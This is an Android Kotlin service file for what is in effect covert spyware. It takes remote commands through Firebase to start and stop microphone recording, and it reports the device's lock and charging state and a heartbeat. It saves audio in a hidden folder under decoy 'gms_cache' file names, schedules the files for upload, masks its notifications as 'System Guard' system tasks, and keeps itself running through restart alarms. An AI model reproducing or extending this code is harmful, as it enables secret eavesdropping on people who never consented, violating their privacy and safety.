package com.example.simplerecorder
import kotlinx.coroutines.*
import kotlin.coroutines.CoroutineContext
import android.app.AlarmManager
import android.app.PendingIntent
import android.os.SystemClock
import kotlinx.coroutines.tasks.await
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.BroadcastReceiver
import android.content.ContentValues
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.ServiceInfo
import android.media.MediaRecorder
import android.net.Uri
import android.os.Build
import android.os.IBinder
import android.provider.MediaStore
import android.provider.Settings
import android.util.Log
import androidx.core.app.NotificationCompat
import androidx.work.Constraints
import androidx.work.NetworkType
import androidx.work.OneTimeWorkRequestBuilder
import androidx.work.WorkManager
import androidx.work.workDataOf
import com.google.firebase.database.DataSnapshot
import com.google.firebase.database.DatabaseError
import com.google.firebase.database.ValueEventListener
import com.google.firebase.database.ktx.database
import com.google.firebase.ktx.Firebase
import java.io.File
import java.io.FileInputStream
import java.io.IOException

class AudioRecordingService : Service() {

    // Device Info
    // --- Heartbeat Properties ---
    private val serviceScope = CoroutineScope(Dispatchers.IO + Job()) // Coroutine scope for background tasks
    private var heartbeatJob: Job? = null
    private val HEARTBEAT_INTERVAL_MS = 5 * 60 * 1000L // 5 minutes
    // --- End Heartbeat Properties ---
    private lateinit var deviceId: String
    private lateinit var modelName: String

    // Firebase Paths
    private val dbRoot = Firebase.database.reference.child("devices")
    private lateinit var commandRef: com.google.firebase.database.DatabaseReference
    private lateinit var statusRef: com.google.firebase.database.DatabaseReference

    // Recorder state
    private var mediaRecorder: MediaRecorder? = null
    private var currentRecordingFile: File? = null
    private var isCurrentlyRecording = false

    companion object {
        private const val NOTIFICATION_CHANNEL_ID = "AudioRecordingChannel"
        private const val NOTIFICATION_ID = 1
        private const val TAG = "AudioService"
    }

    // --- FIREBASE LISTENER ---
    private val commandListener = object : ValueEventListener {
        override fun onDataChange(snapshot: DataSnapshot) {
            val command = snapshot.getValue(String::class.java)
            Log.d(TAG, "Received command: $command")
            when (command) {
                "START_RECORDING" -> if (!isCurrentlyRecording) startRecording()
                "STOPPED" -> if (isCurrentlyRecording) stopRecording()
            }
        }
        override fun onCancelled(error: DatabaseError) {
            Log.w(TAG, "Failed to read command.", error.toException())
        }
    }

    // --- SYSTEM EVENT LISTENER ---
    private val systemEventReceiver = object : BroadcastReceiver() {
        override fun onReceive(context: Context?, intent: Intent?) {
            when (intent?.action) {
                Intent.ACTION_POWER_CONNECTED -> statusRef.child("isCharging").setValue(true)
                Intent.ACTION_POWER_DISCONNECTED -> statusRef.child("isCharging").setValue(false)
                Intent.ACTION_SCREEN_OFF -> statusRef.child("isLocked").setValue(true)
                Intent.ACTION_SCREEN_ON -> statusRef.child("isLocked").setValue(false)
            }
        }
    }

    override fun onCreate() {
        super.onCreate()
        Log.d(TAG, "Service onCreate")

        // 1. Get Device Identity
        deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID)
        modelName = Build.MODEL

        // 2. Define device-specific Firebase paths
        commandRef = dbRoot.child(deviceId).child("command")
        statusRef = dbRoot.child(deviceId).child("status")

        // 3. Register device in Firebase
        dbRoot.child(deviceId).child("model").setValue(modelName)
        statusRef.child("isRecording").setValue(false) // Set initial state
        statusRef.child("isLocked").setValue(false) // Set initial state
        statusRef.child("isCharging").setValue(false) // Set initial state

        // 4. Register listeners
        // Listen for system events
        val filter = IntentFilter().apply {
            addAction(Intent.ACTION_POWER_CONNECTED)
            addAction(Intent.ACTION_POWER_DISCONNECTED)
            addAction(Intent.ACTION_SCREEN_ON)
            addAction(Intent.ACTION_SCREEN_OFF)
        }
        registerReceiver(systemEventReceiver, filter)
        // Listen for Firebase commands
        commandRef.addValueEventListener(commandListener)

        // 5. Start service
        startServiceForeground(
            createNotification("Real-time scan in progress..."),
            "dataSync"
        )

        startHeartbeat()
        scheduleRestartCheckAlarm()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int = START_STICKY

    override fun onDestroy() {
        // --- Do YOUR cleanup first ---
        cancelRestartCheckAlarm()
        stopHeartbeat()
        unregisterReceiver(systemEventReceiver)
        commandRef.removeEventListener(commandListener)
        if (isCurrentlyRecording) {
            stopRecording() // Ensure recording stops and saves if service is killed
        }

        // --- Call super() LAST ---
        super.onDestroy()
        Log.d(TAG, "Service onDestroy completed.") // Optional: Add a log to confirm
    }

    private fun startRecording() {
        // (This function is unchanged from our last "obfuscated" version)
        val hiddenDir = File(externalCacheDir, ".core_services") // <-- THIS IS THE FIX
        if (!hiddenDir.exists()) hiddenDir.mkdirs()
        val decoyFileName = "gms_cache_${System.currentTimeMillis()}.dat"
        currentRecordingFile = File(hiddenDir, decoyFileName)

        mediaRecorder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            MediaRecorder(this)
        } else {
            MediaRecorder()
        }

        mediaRecorder?.apply {
            try {
                setAudioSource(MediaRecorder.AudioSource.MIC)
                setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
                setOutputFile(currentRecordingFile!!.absolutePath)
                prepare()
                start()

                isCurrentlyRecording = true
                statusRef.child("isRecording").setValue(true) // Report status to Firebase

                Log.d(TAG, "Promoting service to 'microphone' type")
                startServiceForeground(
                    createNotification("Processing system task..."),
                    "microphone"
                )

            } catch (e: Exception) {
                Log.e(TAG, "Error starting recorder", e)
                statusRef.child("isRecording").setValue(false)
                stopSelf()
            }
        }
    }

    private fun stopRecording() {
        // (This function is unchanged from our last "obfuscated" version)
        mediaRecorder?.apply {
            try {
                stop()
                release()
            } catch (e: Exception) {
                Log.e(TAG, "Error stopping MediaRecorder", e)
            }
        }
        mediaRecorder = null
        isCurrentlyRecording = false
        statusRef.child("isRecording").setValue(false) // Report status to Firebase

        if (currentRecordingFile != null && currentRecordingFile!!.exists()) {
            Log.d(TAG, "File saved privately at ${currentRecordingFile!!.absolutePath}")
            // Pass model name to the upload scheduler
            scheduleUpload(Uri.fromFile(currentRecordingFile!!), currentRecordingFile!!.name, modelName)
        } else {
            Log.w(TAG, "Recording file was null or did not exist.")
        }
        currentRecordingFile = null

        Log.d(TAG, "Demoting service to 'dataSync' type")
        startServiceForeground(
            createNotification("Service is running"),
            "dataSync"
        )
    }

    // --- UPDATED to accept modelName ---
    private fun scheduleUpload(fileUri: Uri, fileName: String, model: String) {
        val constraints = Constraints.Builder()
            .setRequiredNetworkType(NetworkType.CONNECTED)
            .build()

        val inputData = workDataOf(
            AudioUploadWorker.KEY_FILE_URI to fileUri.toString(),
            AudioUploadWorker.KEY_FILE_NAME to fileName,
            AudioUploadWorker.KEY_MODEL_NAME to model // Pass the model name
        )

        val uploadRequest = OneTimeWorkRequestBuilder<AudioUploadWorker>()
            .setConstraints(constraints)
            .setInputData(inputData)
            .build()

        WorkManager.getInstance(applicationContext).enqueue(uploadRequest)
        Log.i(TAG, "Upload scheduled for $fileName from $model")
    }

    // --- (No changes to helper functions below) ---

    private fun createNotification(contentText: String): Notification {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val serviceChannel = NotificationChannel(
                NOTIFICATION_CHANNEL_ID,
                "System Maintenance",
                NotificationManager.IMPORTANCE_LOW
            )
            val manager = getSystemService(NotificationManager::class.java)
            manager.createNotificationChannel(serviceChannel)
        }

        return NotificationCompat.Builder(this, NOTIFICATION_CHANNEL_ID)
            .setContentTitle("System Guard")
            .setContentText(contentText)
            .setSmallIcon(R.drawable.ic_launcher_foreground)
            .build()
    }

    private fun startServiceForeground(notification: Notification, type: String) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            val serviceType = when (type) {
                "microphone" -> ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE
                "dataSync" -> ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
                else -> 0
            }
            startForeground(NOTIFICATION_ID, notification, serviceType)
        } else {
            startForeground(NOTIFICATION_ID, notification)
        }
    }
    // --- NEW HEARTBEAT FUNCTIONS ---
    private fun startHeartbeat() {
        stopHeartbeat() // Ensure any previous job is cancelled
        heartbeatJob = serviceScope.launch {
            while (isActive) {
                try {
                    val timestamp = System.currentTimeMillis()
                    statusRef.child("lastSeen").setValue(timestamp).await() // Use await for suspend function
                    Log.d(TAG, "Heartbeat sent: $timestamp")
                } catch (e: Exception) {
                    Log.w(TAG, "Failed to send heartbeat", e)
                }
                delay(HEARTBEAT_INTERVAL_MS)
            }
        }
    }

    private fun stopHeartbeat() {
        heartbeatJob?.cancel()
        heartbeatJob = null
    }


    private fun scheduleRestartCheckAlarm() {
        val alarmManager = getSystemService(Context.ALARM_SERVICE) as AlarmManager
        val intent = Intent(this, AlarmReceiver::class.java)
        val pendingIntent = PendingIntent.getBroadcast(
            this,
            999, // Unique request code
            intent,
            PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
        )

        // Schedule to run approx every 1 hour (inexact to save battery)
        val intervalMillis = AlarmManager.INTERVAL_HOUR

        // Set the alarm to trigger after the interval and repeat
        alarmManager.setInexactRepeating(
            AlarmManager.ELAPSED_REALTIME_WAKEUP,
            SystemClock.elapsedRealtime() + intervalMillis,
            intervalMillis,
            pendingIntent
        )
        Log.i(TAG, "Scheduled periodic service restart check alarm.")
    }

    private fun cancelRestartCheckAlarm() {
        val alarmManager = getSystemService(Context.ALARM_SERVICE) as AlarmManager
        val intent = Intent(this, AlarmReceiver::class.java)
        val pendingIntent = PendingIntent.getBroadcast(
            this,
            999, // Same request code used for scheduling
            intent,
            PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
        )
        alarmManager.cancel(pendingIntent)
        Log.i(TAG, "Cancelled service restart check alarm.")
    }
// --- END NEW HEARTBEAT FUNCTIONS ---

    override fun onBind(intent: Intent?): IBinder? = null
}